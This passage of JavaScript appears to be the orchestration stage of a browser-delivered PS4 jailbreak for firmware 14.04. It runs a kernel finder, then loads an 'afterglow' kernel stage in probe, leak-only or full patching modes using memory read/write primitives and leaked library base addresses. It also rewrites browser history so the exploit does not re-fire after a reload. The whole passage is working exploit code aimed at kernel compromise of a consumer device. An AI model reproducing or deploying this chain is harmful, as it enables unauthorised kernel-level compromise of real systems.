            "k hits=" + hits + " maps=" + nmaps);
        } else {
          sayK("vmmap unavailable");
        }

        const blob = report.join("\n") + "\n";
        try {
          await fetch("/api/finder/blob?name=ps4-1404-kfind", {
            method: "POST", body: blob, cache: "no-store",
          });
        } catch (eBlob) {}
        state("kernel finder done - see log", "ok");
      } catch (eFind) {
        mark("KFIND", "FAIL " + ((eFind && eFind.message) || eFind));
      }
      finishUI(true);
      return;
    }

    if (params.get("afterglow")) {
      /* Arming requires a step from the landing page. A probe
         (afterglow=probe) fires no trigger and patches nothing, so a restored
         page may run that. */
      let agOk = false, agRan = false;
      try {
        const ag = await import("./afterglow.js?v=leak38");
        // Exactly what afterglow reaches for, counted rather than guessed.
        const agCtx = {
          p: p, callAddr: callAddr, bufAddr: bufAddr, errno: errno,
          params: params, keepAlive: keepAlive, mark: mark, state: state,
          libkernelBase: libkernelBase, webkitBase: webkitBase,
          stubAddr: stubAddr, off: off, fw: fwKey,
          prepareMany: prepareMany, runPrepared: runPrepared,
        };
        if (params.get("afterglow") === "probe") {
          const probed = ag.probeAfterglow(agCtx);
          agOk = !!(probed && probed.ok);
        } else if (params.get("afterglow") === "leak") {
          /* reads the kernel base and stops. Nothing is patched, so this is
             safe on a firmware whose patch table has not been verified. */
          agRan = true;
          agOk = !!(await ag.runAfterglow(agCtx, {
            leakOnly: true,
            anchor: parseInt(params.get("anchor") || "", 16) || undefined,
          }));
        } else {
          /* set before the call, not after: a throw inside the chain can
             still have fired a shot, and that is the case `ran` is for */
          agRan = true;
          agOk = !!(await ag.runAfterglow(agCtx));
        }
      } catch (agError) {
        mark("AG-FAIL", agError && agError.message ? agError.message : String(agError));
      }
      finishUI(agOk, agRan);
      // Swap the address out. The browser restores the last one after a
      // reload, and an enabler that restarts SceShellUI causes exactly that
      // reload -- so the last address must not be the one that runs the
      // exploit again. Relative, so it lands on this folder's landing page
      // however the files are served -- under a host's subdirectory just as
      // well as at a root.
      try {
        history.replaceState(null, "", "../recon/");
      } catch (e) {}
      // Stop here. Without this the host's own chain would still run
      // afterwards -- afterglow IS the kernel stage, not a prelude to one.
      return;
    }
    mark("JB-END", "afterglow is the kernel stage -- without afterglow= nothing runs here");
    try { if (mainArmed && mainMf && mainOrig && p) { p.write8(mainMf, mainOrig); mainArmed = false; } } catch (e) {}
    try { finishUI(false); } catch (e) {}
  } catch (eOuter) {
    try { mark("JB-THREW", (eOuter && eOuter.message) || String(eOuter)); } catch (e) {}
    try { diag("RUN", false, (eOuter && eOuter.message) || String(eOuter)); } catch (e) {}
    try { clearInterval(watchdog); } catch (e) {}
    // Put it on the television. A failure in the WebKit stage touched
    // NOTHING -- no apm unit spent, no kernel byte written. Reopening the
    // browser is enough; rebooting the console would waste a cycle.
    showRetry();
  }
})();
